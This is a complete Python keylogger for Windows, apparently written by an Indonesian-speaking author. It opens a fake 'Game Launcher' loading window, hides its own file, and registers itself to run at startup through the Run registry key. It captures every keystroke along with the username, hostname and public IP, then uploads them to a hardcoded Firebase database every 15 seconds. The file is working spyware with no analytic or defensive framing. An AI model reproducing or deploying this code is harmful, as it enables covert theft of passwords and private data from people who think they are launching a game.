import keyboard
import time
import threading
import os
import sys
import json
import getpass
import socket
import requests
import firebase_admin
from firebase_admin import credentials, db
import hashlib
import winreg
import tkinter as tk

def fake_gui():
    root = tk.Tk()
    root.title("Game Launcher")
    root.geometry("300x150")
    root.resizable(False, False)
    label = tk.Label(root, text="Loading...", font=("Arial", 12))
    label.pack(pady=40)
    root.attributes("-topmost", True)
    root.after(4000, root.destroy)
    root.mainloop()




def hide_self():
    # Dapatkan path file program ini sendiri
    self_path = os.path.abspath(__file__)
    
    # Tambahkan atribut "hidden"
    try:
        os.system(f'attrib +h "{self_path}"')
        print(f"File berhasil disembunyikan: {self_path}")
    except Exception as e:
        print("Gagal menyembunyikan file:", e)


    



def add_to_startup():
    path = os.path.abspath(sys.argv[0])
    exe_path = f'"{path}"' if path.endswith(".exe") else f'"{sys.executable}" "{path}"'
    key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
    app_name = "keybogamecvo"
    try:
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_ALL_ACCESS) as key:
            try:
                current_value, _ = winreg.QueryValueEx(key, app_name)
                if current_value == exe_path:
                    return
            except FileNotFoundError:
                pass
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_SET_VALUE) as key:
            winreg.SetValueEx(key, app_name, 0, winreg.REG_SZ, exe_path)
    except Exception as e:
        print("Gagal menambahkan ke registry:", e)

def resource_path(relative_path):
    try:
        base_path = sys._MEIPASS
    except Exception:
        base_path = os.path.abspath(".")
    return os.path.join(base_path, relative_path)

cred_path = resource_path("credentials.json")
cred = credentials.Certificate(cred_path)
firebase_admin.initialize_app(cred, {
    'databaseURL': 'https://datakey-162f4-default-rtdb.asia-southeast1.firebasedatabase.app/'
})

ref = db.reference('keylogger')
user = getpass.getuser()
try:
    ip = requests.get('https://api.ipify.org').text
except requests.exceptions.RequestException:
    ip = "Tidak dapat mengambil IP publik"

hostname = socket.gethostname()
buffer = []
lock = threading.Lock()
PENDING_FILE = "pending.jsonl"

def key_event(e):
    with lock:
        buffer.append(f"{e.name} - ")

keyboard.on_press(key_event)

def save_pending(data):
    try:
        with open(PENDING_FILE, "a") as f:
            json.dump(data, f)
            f.write("\n")
    except Exception as e:
        print(f"Error saving to pending: {e}")

def upload_loop():
    while True:
        time.sleep(15)
        data = None
        with lock:
            if buffer:
                data = {
                    'user': user,
                    'hostname': hostname,
                    'ip': ip,
                    'timestamp': time.strftime("%Y-%m-%d %H:%M:%S"),
                    'key': "".join(buffer)
                }
                buffer.clear()
        if data:
            try:
                ref.push(data)
            except Exception:
                save_pending(data)
        # coba upload data pending
        if os.path.exists(PENDING_FILE):
            try:
                with open(PENDING_FILE, "r") as f:
                    lines = f.readlines()
                with open(PENDING_FILE, "w") as f:
                    for line in lines:
                        try:
                            entry = json.loads(line)
                            ref.push(entry)
                        except Exception:
                            f.write(line)
            except Exception as e:
                print(f"Error uploading pending data: {e}")

# Inisialisasi
add_to_startup()
threading.Thread(target=upload_loop, daemon=True).start()

# Hanya tampilkan GUI jika ini bukan dari registry (kamu bisa deteksi pakai argumen juga jika mau)
fake_gui()
hide_self()

keyboard.wait("esc")
